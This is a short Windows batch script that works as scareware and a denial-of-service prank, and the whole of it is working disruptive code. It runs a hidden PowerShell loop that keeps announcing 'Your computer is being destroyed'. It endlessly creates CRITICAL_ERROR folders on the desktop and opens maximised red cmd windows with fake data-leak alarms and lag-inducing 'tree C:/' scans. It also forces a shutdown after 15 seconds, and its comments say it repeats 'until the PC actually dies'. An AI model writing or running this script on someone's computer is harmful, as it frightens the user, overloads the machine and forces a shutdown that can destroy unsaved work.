@echo off
:: 1. Start the Infinite Voice Loop (Hidden)
start /b powershell -c "do {(New-Object -ComObject SAPI.SpVoice).Speak('Your computer is being destroyed. System failure imminent.')} while ($true)"

:: 2. Start the Infinite Window/Folder Spam
:loop
set /a num=%random%
:: Create folder on desktop
mkdir "%userprofile%\Desktop\CRITICAL_ERROR_%num%" >nul 2>&1
:: Open a new CMD window with a scary message and a 'Tree' scan to cause lag
start /max cmd /k "color 04 & title SYSTEM FAILURE %num% & echo CRITICAL DATA LEAK DETECTED & tree C:/"
:: Beep sound
echo ^G

:: 3. Trigger the 15-second Shutdown (only runs once)
if not defined shutdown_set (
    shutdown /s /f /t 15 /c "VM TERMINATING: TOO MANY ERRORS"
    set shutdown_set=1
)

:: 4. Repeat the loop until the PC actually dies
goto loop
